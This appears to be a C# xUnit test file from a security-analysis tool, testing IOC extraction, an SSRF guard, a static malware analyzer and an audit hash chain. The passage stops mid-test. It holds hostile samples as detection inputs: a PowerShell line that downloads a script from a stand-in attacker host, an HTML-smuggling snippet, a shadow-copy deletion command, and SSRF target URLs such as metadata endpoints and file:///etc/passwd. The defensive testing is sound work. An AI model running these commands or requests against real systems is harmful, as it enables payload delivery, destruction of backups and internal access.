using System.Net;
using System.Security.Cryptography;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using NineLives.Security.Middleware;
using Xunit;

namespace NineLives.Tests;

public sealed class CoreAnalysisTests
{
    // =========================================================================
    // IocExtractor Tests
    // =========================================================================

    [Fact]
    public void IocExtractor_DefangAndRefang_RoundTripsUrlsEmailsAndDomains()
    {
        var extractor = new IocExtractor();

        var defangedUrl = extractor.Defang("https://evil.example.com/login?a=1");
        Assert.Equal("hxxps://evil[.]example[.]com/login?a=1", defangedUrl);
        Assert.Equal("https://evil.example.com/login?a=1", extractor.Refang(defangedUrl));

        var defangedHttp = extractor.Defang("http://198.51.100.42/payload.exe");
        Assert.Equal("hxxp://198[.]51[.]100[.]42/payload[.]exe", defangedHttp);
        Assert.Equal("http://198.51.100.42/payload.exe", extractor.Refang(defangedHttp));

        var defangedEmail = extractor.Defang("phisher@malicious.org");
        Assert.Equal("phisher[@]malicious[.]org", defangedEmail);
        Assert.Equal("phisher@malicious.org", extractor.Refang(defangedEmail));

        // Alternate bracket/paren/brace styles + [:] colon defanging
        Assert.Equal(
            "https://c2.attacker.net/stage",
            extractor.Refang("hxxps[:]//c2(.)attacker{.}net/stage"));
        Assert.Equal(
            "ops@threat.io",
            extractor.Refang("ops(@)threat[.]io"));
    }

    [Fact]
    public void IocExtractor_Extract_ParsesAllIndicatorTypesAndDeduplicates()
    {
        var extractor = new IocExtractor();

        const string sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855";
        const string sha1 = "da39a3ee5e6b4b0d3255bfef95601890afd80709";
        const string md5 = "d41d8cd98f00b204e9800998ecf8427e";

        var raw = $"""
            Alert triggered for cve-2025-12345 and duplicate CVE-2025-12345.
            Phishing URL: hxxps://login[.]evil-phish[.]com/oauth/token?id=99,
            Duplicate URL: https://login.evil-phish.com/oauth/token?id=99.
            Direct IPv4 C2: 198[.]51[.]100[.]77 and repeat 198.51.100.77
            Direct IPv6 C2: 2606:4700:4700::1111
            Standalone domain: dropzone[.]attacker[.]xyz
            Sender: actor[@]spoofed-mail[.]net and ACTOR@SPOOFED-MAIL.NET
            Hashes:
              SHA256: {sha256.ToUpperInvariant()} / {sha256}
              SHA1: {sha1}
              MD5: {md5}
            """;

        var iocs = extractor.Extract(raw);

        Assert.Single(iocs, i => i.Type == IocType.Cve && i.Value == "CVE-2025-12345");
        Assert.Single(iocs, i => i.Type == IocType.Url && i.Value == "https://login.evil-phish.com/oauth/token?id=99");
        Assert.Single(iocs, i => i.Type == IocType.IpAddress && i.Value == "198.51.100.77");
        Assert.Single(iocs, i => i.Type == IocType.IpAddress && i.Value == "2606:4700:4700::1111");
        Assert.Single(iocs, i => i.Type == IocType.Domain && i.Value == "login.evil-phish.com");
        Assert.Single(iocs, i => i.Type == IocType.Domain && i.Value == "dropzone.attacker.xyz");
        Assert.Single(iocs, i => i.Type == IocType.Domain && i.Value == "spoofed-mail.net");
        Assert.Single(iocs, i => i.Type == IocType.Email && i.Value == "actor@spoofed-mail.net");
        Assert.Single(iocs, i => i.Type == IocType.Sha256 && i.Value == sha256);
        Assert.Single(iocs, i => i.Type == IocType.Sha1 && i.Value == sha1);
        Assert.Single(iocs, i => i.Type == IocType.Md5 && i.Value == md5);

        // Defanged values are populated safely
        var urlIoc = Assert.Single(iocs, i => i.Type == IocType.Url);
        Assert.StartsWith("hxxps://", urlIoc.DefangedValue);
        Assert.Contains("[.]", urlIoc.DefangedValue);

        var emailIoc = Assert.Single(iocs, i => i.Type == IocType.Email);
        Assert.Equal("actor[@]spoofed-mail[.]net", emailIoc.DefangedValue);
    }

    /// <summary>Every tool and every analyst has another way to make an address harmless.</summary>
    /// <summary>What is behind an address does not belong to it, whatever is in front. It can be a password.</summary>
    [Theory]
    [InlineData("[url=https://forum.example/page]click here[/url]", "https://forum.example/page")]
    [InlineData("Endpoint=https://storage.example/;AccountKey=abc123==;Suffix=x", "https://storage.example/")]
    [InlineData("[Open](https://a.example/go?u=https://b.example/x)[More](https://c.example/)", "https://a.example/go?u=https://b.example/x https://b.example/x https://c.example/")]
    [InlineData("{\"a\":\"url=https://a.example/x\\nNext line\"}", "https://a.example/x")]
    [InlineData("{\"a\":\"<a href=\\\"https://a.example/?u=https://b.example/x\\\">\"}", "https://a.example/?u=https://b.example/x https://b.example/x")]
    [InlineData("u=https://a.example/x,https://b.example/y", "https://a.example/x https://b.example/y")]
    public void AddressBehindAnEqualsSign_EndsWhereItEnds(string text, string links) =>
        Assert.Equal(links.Split(' '), new IocExtractor().Extract(text).Where(i => i.Type == IocType.Url).Select(i => i.Value));

    [Fact]
    public void ManyClosingBrackets_AreReadQuickly()
    {
        var text = string.Concat(Enumerable.Repeat($"=https://a.example/{new string(')', 1_980)}\n", 2_500));

        var elapsed = TimeLimit.Start();
        new IocExtractor().Extract(text);
        TimeLimit.Check(elapsed, seconds: 5);
    }

    /// <summary>In XML and in pages, a sign of the query is written with a name or a number.</summary>
    [Theory]
    [InlineData("https://sign-in.example/a?b=1&amp;c=2")]
    [InlineData("https://sign-in.example/a?b=1&AMP;c=2")]
    [InlineData("https://sign-in.example/a?b=1&#38;c=2")]
    [InlineData("https://sign-in.example/a?b=1&#038;c=2")]
    [InlineData("https://sign-in.example/a?b=1&#x0026;c=2")]
    [InlineData("https://sign-in.example/a?b=1&amp;amp;c=2")]
    [InlineData("https://sign-in.example/a?b=1&c=2")]
    public void QueryOfALink_IsWhole(string text) =>
        Assert.Equal("https://sign-in.example/a?b=1&c=2", Assert.Single(new IocExtractor().Extract(text), i => i.Type == IocType.Url).Value);

    [Theory]
    [InlineData("https://one.example/go?a=1&amp;next=https://two.example/login&b=2")]
    [InlineData("https://one.example/go?next=https://two.example/login")]
    [InlineData("https://one.example&https://two.example/login")]
    public void AddressInAnotherOne_IsFound(string text) =>
        Assert.Contains(new IocExtractor().Extract(text), i => i.Type == IocType.Url && i.Value == "https://two.example/login");

    /// <summary>Tables that were copied from Google Sheets have the values of their cells in such an attribute.</summary>
    [Theory]
    [InlineData("<td data-sheets-value=\"{&quot;2&quot;:&quot;https://sign-in.example/a&quot;}\">")]
    [InlineData("<td title='&#34;https://sign-in.example/a&#34;'>")]
    [InlineData("&lt;https://sign-in.example/a&gt;")]
    public void LinkInAnAttribute_EndsAtTheQuotationMark(string html) =>
        Assert.Equal("https://sign-in.example/a", Assert.Single(new IocExtractor().Extract(html), i => i.Type == IocType.Url).Value);

    [Theory]
    [InlineData("hxxps[://]evil-c2[.]net/a", "https://evil-c2.net/a")]
    [InlineData("hxxps[:]//evil-c2(dot)net/a", "https://evil-c2.net/a")]
    [InlineData("hXXps://evil-c2 [.] net/a", "https://evil-c2.net/a")]
    [InlineData("h**ps://evil-c2[dot]net/a", "https://evil-c2.net/a")]
    [InlineData("ttps://evil-c2 DOT net/a", "https://evil-c2.net/a")]
    [InlineData("meow://evil-c2[.net/a", "http://evil-c2.net/a")]
    [InlineData("https:\\\\evil-c2.]net\\a", "https://evil-c2.net/a")]
    [InlineData("https://evil-c2\\.net/a", "https://evil-c2.net/a")]
    [InlineData("https://evil-c2.net/a(b)c)", "https://evil-c2.net/a(b)c")]
    [InlineData("https://other.example/|https://evil-c2.net/a", "https://evil-c2.net/a")]
    [InlineData("https://other.example/ahttps://evil-c2.net/a", "https://evil-c2.net/a")]
    [InlineData("https://other.example/?u=https%3A%2F%2Fevil-c2.net%2Fa&b=1", "https://evil-c2.net/a")]
    [InlineData("https://web.example/https://evil-c2.net/a", "https://web.example/https://evil-c2.net/a")]
    [InlineData("*.evil-c2.net", "evil-c2.net")]
    [InlineData("hxxps://evil-c2\u3002net/a", "https://evil-c2.net/a")]
    [InlineData("https:\\/\\/evil-c2.net\\/a", "https://evil-c2.net/a")]
    [InlineData("https://evil-c2.net/a\\nRegards", "https://evil-c2.net/a")]
    [InlineData("https://evil-c2.net\\login.php", "https://evil-c2.net/login.php")]
    [InlineData("https://www.evil-c2 DOT net/a", "https://www.evil-c2.net/a")]
    [InlineData("https://evil-c2.net/?q=50%25&u=x%2Fy", "https://evil-c2.net/?q=50%25&u=x%2Fy")]
    [InlineData("https://other.example/?u=https%3A%2F%2Fevil-c2.net%2F%3Fq%3D50%2525", "https://evil-c2.net/?q=50%25")]
    [InlineData("evil-c2[.]zip", "evil-c2.zip")]
    [InlineData("evil-c2[.]ninja", "evil-c2.ninja")]
    [InlineData("https://evil-c2.ninja/", "evil-c2.ninja")]
    [InlineData("fxp://evil-c2[.]net/a", "evil-c2.net")]
    [InlineData("tcp://198.51.100.77:4444", "198.51.100.77")]
    [InlineData("198[dot]51[dot]100[dot]77", "198.51.100.77")]
    [InlineData("2606[:]4700[:]4700[:][:]1111", "2606:4700:4700::1111")]
    [InlineData("actor(at)evil-c2(dot)net", "actor@evil-c2.net")]
    [InlineData("actor AT evil-c2 DOT net", "actor@evil-c2.net")]
    public void IocExtractor_Extract_ReadsEveryUsualNotation(string text, string value) =>
        Assert.All([text, $"Observed {text} in the log", $"IOC,{text},high\n"], t => Assert.Contains(value, new IocExtractor().Extract(t).Select(i => i.Value)));

    /// <summary>A wrong indicator costs more than none, because someone may block it.</summary>
    [Theory]
    [InlineData("127.0.0.1 and ::1 and 0.0.0.0 and 255.255.255.255")]
    [InlineData("invoice.zip and notes.one and C:\\Tools\\run.com")]
    [InlineData("http://ocsp.authority.org0C")]
    [InlineData("digest.update(x) and [Tasks.]add")]
    [InlineData("Look at the garden. Meet AT noon (dot)")]
    [InlineData("https%3A and *.js and a[.5]")]
    [InlineData("server.local and printer.corp")]
    [InlineData("US DOT NO 1234567 and CALIFORNIA DOT IS CLOSED")]
    [InlineData("SEE YOU AT NOON DOT ME")]
    [InlineData("ann@garden.local DOT IS CLOSED")]
    [InlineData("\u8BF7\u6253\u5F00Teams\u3002AI\u529F\u80FD")]
    [InlineData("[Editor's note.]It was late")]
    [InlineData("payload[.]exe and index[.]html")]
    public void IocExtractor_Extract_LeavesOrdinaryTextAlone(string text) => Assert.Empty(new IocExtractor().Extract(text));

    [Fact]
    public void IocExtractor_Extract_EndsAnAddressWhereItsCertificateDoes() =>
        Assert.Equal("http://crl.authority.org/root.crl", Assert.Single(new IocExtractor().Extract("http://crl.authority.org/root.crl0F"), i => i.Type == IocType.Url).Value);

    [Theory]
    [InlineData("a.")]
    [InlineData("a%")]
    [InlineData("a[.")]
    [InlineData("a [.] ")]
    [InlineData("https://(")]
    [InlineData("https://a.net/(h")]
    [InlineData("a AT b DOT ")]
    [InlineData("a[.]a.")]
    [InlineData("https%3A%2F%2F")]
    [InlineData("a@a.")]
    [InlineData("1.")]
    [InlineData("::")]
    public void IocExtractor_Extract_StaysFastOnHostileInput(string unit)
    {
        // Quadratic matching took more than 20 seconds here, on input that any attached file can contain.
        var input = string.Concat(Enumerable.Repeat(unit, 1_000_000 / unit.Length)) + " real.person@evil-c2.net";

        var elapsed = TimeLimit.Start();
        var iocs = new IocExtractor().Extract(input);

        TimeLimit.Check(elapsed, seconds: 5);
        Assert.Contains(iocs, i => i.Value == "real.person@evil-c2.net");
    }

    [Fact]
    public void IocExtractor_Extract_HandlesNullOrWhitespaceGracefully()
    {
        var extractor = new IocExtractor();

        Assert.Empty(extractor.Extract(null));
        Assert.Empty(extractor.Extract(string.Empty));
        Assert.Empty(extractor.Extract("   \t\r\n  "));
    }

    // =========================================================================
    // SsrfGuard Tests
    // =========================================================================

    [Theory]
    [InlineData("127.0.0.1")]
    [InlineData("10.0.0.1")]
    [InlineData("172.16.0.1")]
    [InlineData("192.168.1.1")]
    [InlineData("169.254.169.254")]
    [InlineData("100.64.0.1")]
    [InlineData("::1")]
    [InlineData("fc00::1")]
    [InlineData("fe80::1")]
    [InlineData("::ffff:169.254.169.254")]
    [InlineData("::")]
    [InlineData("::127.0.0.1")]
    [InlineData("::ffff:0:10.0.0.1")] // IPv4-translated
    [InlineData("ff02::1")]
    [InlineData("fec0::1")]
    [InlineData("100::1")]
    [InlineData("5f00::1")]
    [InlineData("4000::1")] // not assigned to anyone
    [InlineData("2001:db8::1")]
    [InlineData("3fff:123::1")]
    [InlineData("2001:20::1")]
    [InlineData("2002:a00:1::1")] // 6to4 around 10.0.0.1
    [InlineData("64:ff9b::a9fe:a9fe")] // NAT64 around 169.254.169.254
    public void SsrfGuard_IsBlockedIpAddress_BlocksPrivateLoopbackMetadataAndReservedRanges(string ip)
    {
        var guard = new SsrfGuard();
        var parsed = IPAddress.Parse(ip);

        Assert.True(guard.IsBlockedIpAddress(parsed));
    }

    /// <summary>The proxy decides for the detonation browsers, the guard for NineLives itself. Neither may be laxer.</summary>
    [Fact]
    public void EgressProxy_BlocksTheSameInternalAddressesAsTheGuard()
    {
        var directory = new DirectoryInfo(AppContext.BaseDirectory);
        while (!File.Exists(Path.Combine(directory!.FullName, "NineLives.slnx")))
        {
            directory = directory.Parent;
        }

        var blocked = File.ReadLines(Path.Combine(directory.FullName, "deploy", "squid", "squid.conf"))
            .Select(line => line.Split(' ', StringSplitOptions.RemoveEmptyEntries))
            .Where(words => words is ["acl", "blocked_dst_ipv4" or "blocked_dst_ipv6", "dst", _])
            .Select(words => IPNetwork.Parse(words[3]))
            .ToList();
        var guard = new SsrfGuard();

        Assert.True(blocked.Count > 20);
        Assert.All(blocked, network => Assert.True(guard.IsBlockedIpAddress(network.BaseAddress), $"The guard allows {network}"));
        Assert.All(
            new[]
            {
                "0.1.2.3", "10.219.3.4", "100.64.0.1", "127.0.0.1", "169.254.169.254", "168.63.129.16", "172.31.0.1", "192.168.1.1", "224.0.0.1", "255.255.255.255",
                "192.88.99.1", "198.51.100.1", "203.0.113.1", "::1", "::", "::127.0.0.1", "::10.0.0.1", "3fff:fff::1", "2001:1ff::1", "fd00::1", "fe80::1", "fec0::1", "ff02::1", "2001::1", "2002:a00:1::", "64:ff9b:1::1",
                "64:ff9b::10.0.0.5", "64:ff9b::100.127.0.1", "64:ff9b::127.0.0.1", "64:ff9b::169.254.169.254", "64:ff9b::172.31.0.1", "64:ff9b::192.168.1.1", "64:ff9b::168.63.129.16"
            }.Select(IPAddress.Parse),
            address =>
            {
                Assert.True(guard.IsBlockedIpAddress(address), $"The guard allows {address}");
                Assert.True(blocked.Any(network => network.Contains(address)), $"The proxy allows {address}");
            });
        Assert.DoesNotContain(blocked, network => network.Contains(IPAddress.Parse("64:ff9b::8.8.8.8")) || network.Contains(IPAddress.Parse("2606:4700::1111")) || network.Contains(IPAddress.Parse("::ffff:1.1.1.1")));

        // Mistakes are at the edges: the last address of each network, and the ones before and after it
        var edges = blocked.SelectMany(network =>
        {
            var size = network.BaseAddress.GetAddressBytes().Length;
            var first = new System.Numerics.BigInteger(network.BaseAddress.GetAddressBytes(), isUnsigned: true, isBigEndian: true);
            var end = first + (System.Numerics.BigInteger.One << ((size * 8) - network.PrefixLength));
            return new[] { first - 1, first, end - 1, end }.Where(n => n >= 0 && n < System.Numerics.BigInteger.One << (size * 8)).Select(n =>
            {
                var bytes = n.ToByteArray(isUnsigned: true, isBigEndian: true);
                return new IPAddress([.. new byte[size - bytes.Length], .. bytes]);
            });
        }).Distinct().ToList();
        Assert.True(edges.Count > 60);
        Assert.Contains(IPAddress.Parse("172.32.0.0"), edges);
        // The guard also refuses the parts of IPv6 that nobody has been given, so no network leads there
        static bool IsUnassigned(IPAddress address) => address.GetAddressBytes() is { Length: 16 } bytes && (bytes[0] & 0xE0) != 0x20;
        Assert.Equal(
            edges.Where(address => guard.IsBlockedIpAddress(address) && !IsUnassigned(address)),
            edges.Where(address => blocked.Any(network => network.Contains(address)) && !IsUnassigned(address)));
        Assert.All(edges.Where(address => blocked.Any(network => network.Contains(address))), address => Assert.True(guard.IsBlockedIpAddress(address), $"The guard allows {address}"));
    }

    [Theory]
    [InlineData("2001:db8:1:2:3:4:5:6", "2001:db8:1:2:ffff::1", true)]
    [InlineData("2001:db8:1:2::1", "2001:db8:1:3::1", false)]
    [InlineData("203.0.113.7", "203.0.113.8", false)]
    public void RateLimit_CountsAnIpv6NetworkAsOneClient(string first, string second, bool same) =>
        Assert.Equal(same, SlidingWindowRateLimiterMiddleware.NetworkOf(first) == SlidingWindowRateLimiterMiddleware.NetworkOf(second));

    [Theory]
    [InlineData("1.1.1.1")]
    [InlineData("2606:4700:4700::1111")]
    [InlineData("2a00:1450:4001:82b::200e")]
    [InlineData("64:ff9b::808:808")] // NAT64 around 8.8.8.8
    [InlineData("::ffff:8.8.8.8")]
    [InlineData("8.8.8.8")]
    public void SsrfGuard_IsBlockedIpAddress_AllowsPublicRoutableIps(string ip)
    {
        var guard = new SsrfGuard();
        var parsed = IPAddress.Parse(ip);

        Assert.False(guard.IsBlockedIpAddress(parsed));
    }

    [Theory]
    [InlineData("http://127.0.0.1/admin")]
    [InlineData("http://10.0.0.1/internal")]
    [InlineData("http://172.16.0.1/panel")]
    [InlineData("http://192.168.1.1/router")]
    [InlineData("http://169.254.169.254/latest/meta-data/")]
    [InlineData("http://100.64.0.1/cgnat")]
    [InlineData("http://[::1]:8080/")]
    [InlineData("http://[fc00::1]/")]
    [InlineData("http://[fe80::1]/")]
    [InlineData("http://[::ffff:169.254.169.254]/latest/meta-data/")]
    [InlineData("file:///etc/passwd")]
    [InlineData("gopher://127.0.0.1:6379/_INFO")]
    [InlineData("http://localhost/secret")]
    [InlineData("http://metadata.internal/computeMetadata/v1/")]
    [InlineData("http://user:pass@1.1.1.1/")]
    [InlineData("http://docker-proxy:2375/containers/json")]
    public async Task SsrfGuard_ValidateUrlAsync_BlocksAllSsrfTargets(string url)
    {
        var guard = new SsrfGuard();

        var result = await guard.ValidateUrlAsync(url);

        Assert.False(result.IsAllowed);
        Assert.False(string.IsNullOrWhiteSpace(result.Reason));
    }

    /// <summary>These names have a meaning inside of a network, whatever address the name server gives for them at this moment.</summary>
    [Theory]
    [InlineData("http://metadata.google.internal/", "'metadata.google.internal' is blocked")]
    [InlineData("http://METADATA.Internal./", "'metadata.internal' is blocked")]
    [InlineData("http://nas.home.arpa/", "'nas.home.arpa' is blocked")]
    [InlineData("http://printer.local/", "'printer.local' is blocked")]
    [InlineData("http://a.localhost/", "'a.localhost' is blocked")]
    [InlineData("http://server.localdomain/", "'server.localdomain' is blocked")]
    [InlineData("http://docker-proxy/", "Single-label internal hostname 'docker-proxy'")]
    [InlineData("http://internal.example.net/", null)]
    [InlineData("http://mylocal/", "Single-label")]
    [InlineData("http://notlocal.example.net/", null)]
    [InlineData("http://two-addresses.example.net/", "resolved to blocked IP address '10.0.0.5'")]
    [InlineData("http://nobody.example.net/", "does not resolve to an address")]
    [InlineData("ftp://internal.example.net/", "Disallowed URL scheme 'ftp'")]
    [InlineData("internal.example.net", "Invalid absolute URL")]
    [InlineData(" ", "must not be empty")]
    [InlineData("http://./", "")]
    public async Task SsrfGuard_KnowsNamesThatOnlyMeanSomethingInside(string url, string? reason)
    {
        var guard = new SsrfGuard((host, _) => Task.FromResult<IPAddress[]>(host switch
        {
            "two-addresses.example.net" => [IPAddress.Parse("8.8.8.8"), IPAddress.Parse("10.0.0.5")],
            "nobody.example.net" => [],
            _ => [IPAddress.Parse("8.8.8.8")]
        }));

        var result = await guard.ValidateUrlAsync(url);

        Assert.Equal((reason is null, reason is null), (result.IsAllowed, result.Reason is null));
        Assert.Contains(reason ?? string.Empty, result.Reason ?? string.Empty, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("https://1.1.1.1/")]
    [InlineData("https://8.8.8.8/dns-query")]
    [InlineData("https://[2606:4700:4700::1111]/")]
    public async Task SsrfGuard_ValidateUrlAsync_AllowsPublicIpUrls(string url)
    {
        var guard = new SsrfGuard();

        var result = await guard.ValidateUrlAsync(url);

        Assert.True(result.IsAllowed, $"Expected '{url}' to be allowed but got: {result.Reason}");
        Assert.Null(result.Reason);
        Assert.NotEmpty(result.ResolvedAddresses);
    }

    // =========================================================================
    // StaticArtifactAnalyzer Tests
    // =========================================================================

    [Fact]
    public void StaticArtifactAnalyzer_DetectsPeMzMagicBytesAndExactDigests()
    {
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor());

        // Minimal valid DOS/MZ header pointing e_lfanew (offset 0x3C) to 0x40 with "PE\0\0"
        var peBytes = new byte[128];
        peBytes[0] = 0x4D; // 'M'
        peBytes[1] = 0x5A; // 'Z'
        BitConverter.GetBytes(0x40).CopyTo(peBytes, 0x3C);
        peBytes[0x40] = 0x50; // 'P'
        peBytes[0x41] = 0x45; // 'E'
        peBytes[0x42] = 0x00;
        peBytes[0x43] = 0x00;
        Encoding.ASCII.GetBytes("https://c2.badactor.org/beacon").CopyTo(peBytes, 0x50);

        var result = analyzer.Analyze("dropper.exe", peBytes);

        Assert.Equal("Windows PE Executable (MZ/PE)", result.DetectedFileType);
        Assert.Equal(peBytes.Length, result.SizeBytes);
        Assert.Equal(Convert.ToHexStringLower(SHA256.HashData(peBytes)), result.Sha256);
        Assert.Equal(Convert.ToHexStringLower(SHA1.HashData(peBytes)), result.Sha1);
        Assert.Equal(Convert.ToHexStringLower(MD5.HashData(peBytes)), result.Md5);
        Assert.Contains(result.CarvedIocs, i => i.Type == IocType.Url && i.Value == "https://c2.badactor.org/beacon");

        // MZ-only stub without full PE signature
        var mzOnly = new byte[] { 0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00 };
        var mzResult = analyzer.Analyze("stub.bin", mzOnly);
        Assert.Equal("Windows MZ Executable", mzResult.DetectedFileType);
    }

    [Fact]
    public void StaticArtifactAnalyzer_DetectsHighEntropyPackedPayload()
    {
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor());

        // Uniform distribution across all 256 byte values -> Shannon entropy == 8.0 bits/byte (>= 7.2)
        var packedPayload = new byte[4096];
        for (var i = 0; i < packedPayload.Length; i++)
        {
            packedPayload[i] = (byte)(i % 256);
        }

        var result = analyzer.Analyze("packed.bin", packedPayload);

        Assert.True(result.IsHighEntropy);
        Assert.True(result.ShannonEntropy >= 7.2, $"Expected entropy >= 7.2, got {result.ShannonEntropy}");
        Assert.Contains(result.Findings, f => f.Contains("High Shannon entropy", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void StaticArtifactAnalyzer_MatchesBuiltInYaraRulesAndCarvesIocs()
    {
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor());

        // 1. PowerShell EncodedCommand / DownloadString
        var psContent = Encoding.UTF8.GetBytes(
            "powershell.exe -EncodedCommand SQBFAFgA ; (New-Object Net.WebClient).DownloadString('https://stage.evil-ops.net/a.ps1')");
        var psResult = analyzer.Analyze("loader.ps1", psContent);
        Assert.Contains(psResult.MatchedRules, r => r.RuleId == "NL-YARA-001");
        Assert.Contains(psResult.CarvedIocs, i => i.Type == IocType.Url && i.Value == "https://stage.evil-ops.net/a.ps1");

        // 2. HTML smuggling (atob + Blob + createObjectURL)
        var htmlContent = Encoding.UTF8.GetBytes(
            "<html><script>const raw = atob('TVqQ'); const b = new Blob([raw]); const u = URL.createObjectURL(b);</script></html>");
        var htmlResult = analyzer.Analyze("statement.html", htmlContent);
        Assert.Contains(htmlResult.MatchedRules, r => r.RuleId == "NL-YARA-007");
        Assert.Equal("HTML / Script Document", htmlResult.DetectedFileType);

        // 3. Ransomware shadow copy deletion
        var ransomContent = Encoding.UTF8.GetBytes("cmd.exe /c vssadmin delete shadows /all /quiet");
        var ransomResult = analyzer.Analyze("locker.bat", ransomContent);
        Assert.Contains(ransomResult.MatchedRules, r => r.RuleId == "NL-YARA-006");
        Assert.True(ransomResult.RiskScore >= 35);

        // 4. Double-extension lure filename (invoice.pdf.exe)
        var lurePayload = new byte[64];
        lurePayload[0] = 0x4D;
        lurePayload[1] = 0x5A;
        var lureResult = analyzer.Analyze("invoice.pdf.exe", lurePayload);
        Assert.Contains(lureResult.MatchedRules, r => r.RuleId == "NL-YARA-010");
        Assert.True(lureResult.Verdict is ThreatVerdict.Suspicious or ThreatVerdict.Malicious);
    }

    // =========================================================================
    // AuditHashChain Tests
    // =========================================================================

    [Fact]
    public void AuditHashChain_DeterministicChainingAndTamperDetection()
    {
        var chain = new AuditHashChain();
        Assert.Equal(new string('0', 64), chain.GenesisHash);

        var t0 = new DateTimeOffset(2026, 12, 16, 10, 0, 0, TimeSpan.Zero);

        AuditEntry BuildEntry(long seq, string prevHash, string detailsJson)
        {
            var entryId = $"aud_{seq:D4}";
            var ts = t0.AddSeconds(seq);
            var hash = chain.ComputeEntryHash(
                seq, entryId, ts, "analyst@corp.local", NineLivesRoles.SocAnalyst,
                "SAML2", "10.20.30.40", "case.create", "InvestigationCase", $"CASE-{seq}",
                "Success", detailsJson, prevHash);

            return new AuditEntry(
                seq, entryId, ts, "analyst@corp.local", NineLivesRoles.SocAnalyst,
                "SAML2", "10.20.30.40", "case.create", "InvestigationCase", $"CASE-{seq}",
                "Success", detailsJson, prevHash, hash);
        }

        // Deterministic hash verification
        var e1 = BuildEntry(1, chain.GenesisHash, "{\"step\":1}");
        var e1Again = BuildEntry(1, chain.GenesisHash, "{\"step\":1}");
        Assert.Equal(e1.EntryHash, e1Again.EntryHash);

        var e2 = BuildEntry(2, e1.EntryHash, "{\"step\":2}");
        var e3 = BuildEntry(3, e2.EntryHash, "{\"step\":3}");

        var validResult = chain.VerifyChain([e1, e2, e3]);
        Assert.True(validResult.IsValid);
        Assert.Equal(3, validResult.TotalEntries);
        Assert.Null(validResult.FirstBrokenSequenceId);

        // 1. Tampered DetailsJson detected
        var tamperedDetails = e2 with { DetailsJson = "{\"step\":999}" };
        var tamperedResult = chain.VerifyChain([e1, tamperedDetails, e3]);
        Assert.False(tamperedResult.IsValid);
        Assert.Equal(2, tamperedResult.FirstBrokenSequenceId);

        // 2. Broken PreviousHash detected
        var brokenPrev = e2 with { PreviousHash = new string('f', 64) };
        var brokenPrevResult = chain.VerifyChain([e1, brokenPrev, e3]);
        Assert.False(brokenPrevResult.IsValid);
        Assert.Equal(2, brokenPrevResult.FirstBrokenSequenceId);

        // 3. Skipped SequenceId detected (e.g., sequence 1 followed by sequence 3)
        var skippedResult = chain.VerifyChain([e1, e3]);
        Assert.False(skippedResult.IsValid);
        Assert.Equal(3, skippedResult.FirstBrokenSequenceId);

        // Somebody who knows how a hash is made leaves only one trace each. Here an entry was taken out, and the next one fitted in.
        void BreaksAt(long sequenceId, string reason, params AuditEntry[] entries)
        {
            var result = chain.VerifyChain(entries);
            Assert.Equal((false, sequenceId), (result.IsValid, result.FirstBrokenSequenceId));
            Assert.StartsWith(reason, result.FailureReason, StringComparison.Ordinal);
        }

        BreaksAt(3, "Sequence continuity broken: expected 2, found 3", e1, BuildEntry(3, e1.EntryHash, "{\"step\":3}"));
        BreaksAt(1, "Sequence continuity broken: expected 2, found 1", e1, BuildEntry(1, e1.EntryHash, "{}"));
        BreaksAt(2, "Sequence continuity broken: expected 1, found 2", BuildEntry(2, chain.GenesisHash, "{}"));

        // An entry was changed with its own hash, so that only the next one still knows the old one
        var forged = BuildEntry(2, e1.EntryHash, "{\"step\":\"nothing\"}");
        BreaksAt(3, "PreviousHash continuity mismatch", e1, forged, e3);
        BreaksAt(1, "PreviousHash continuity mismatch", BuildEntry(1, new string('f', 64), "{}"));
        BreaksAt(2, "EntryHash integrity failure", e1, e2 with { Actor = "somebody.else@corp.local" });

        // From a known position on
        Assert.True(chain.VerifyChain([e3], new AuditChainPosition(2, e2.EntryHash)).IsValid);
        Assert.False(chain.VerifyChain([e3], new AuditChainPosition(2, forged.EntryHash)).IsValid);
        Assert.False(chain.VerifyChain([e3], new AuditChainPosition(1, e2.EntryHash)).IsValid);
    }

    /// <summary>Every field is part of the hash, and no two entries can have the same text by moving a letter over the border of a field.</summary>
    [Fact]
    public void EveryFieldOfAnEntry_IsPartOfItsHash()
    {
        var chain = new AuditHashChain();
        var entry = new AuditEntry(1, "aud_1", new DateTimeOffset(2026, 12, 16, 10, 0, 0, TimeSpan.Zero), "ana", "SocAnalyst", "SAML2", "203.0.113.7", "case.update", "Case", "CASE-1", "Success", "{}", chain.GenesisHash, "");
        string HashOf(AuditEntry e) => chain.ComputeEntryHash(e.SequenceId, e.EntryId, e.TimestampUtc, e.Actor, e.ActorRole, e.AuthMethod, e.SourceIp, e.Action, e.ResourceType, e.ResourceId, e.Outcome, e.DetailsJson, e.PreviousHash);
        entry = entry with { EntryHash = HashOf(entry) };
        AuditEntry[] changed =
        [
            entry with { SequenceId = 2 }, entry with { EntryId = "aud_2" }, entry with { TimestampUtc = entry.TimestampUtc.AddTicks(1) }, entry with { Actor = "bob" }, entry with { ActorRole = "PlatformAdmin" },
            entry with { AuthMethod = "ApiKey" }, entry with { SourceIp = "203.0.113.8" }, entry with { Action = "case.delete" }, entry with { ResourceType = "Chamber" }, entry with { ResourceId = "CASE-2" },
            entry with { Outcome = "Denied" }, entry with { DetailsJson = "{ }" }, entry with { PreviousHash = new string('1', 64) }, entry with { EntryHash = "" }, entry with { EntryHash = entry.EntryHash[..63] },
            entry with { Actor = "ana|SocAnalyst", ActorRole = "" }, entry with { Actor = "an", ActorRole = "a|SocAnalyst" }, entry with { Actor = "ana\\", ActorRole = "|SocAnalyst" }
        ];

        Assert.True(chain.IsUnchanged(entry));
        Assert.True(chain.IsUnchanged(entry with { TimestampUtc = entry.TimestampUtc.ToOffset(TimeSpan.FromHours(11)) }));
        Assert.All(changed, e => Assert.False(chain.IsUnchanged(e), e.ToString()));
    }

    [Fact]
    public void AuditHashChain_FormatAsCef_EscapesHeaderAndExtensionSpecialCharacters()
    {
        var chain = new AuditHashChain();
        var ts = new DateTimeOffset(2026, 12, 16, 10, 5, 0, TimeSpan.Zero);

        var entry = new AuditEntry(
            SequenceId: 7,
            EntryId: "aud_0007",
            TimestampUtc: ts,
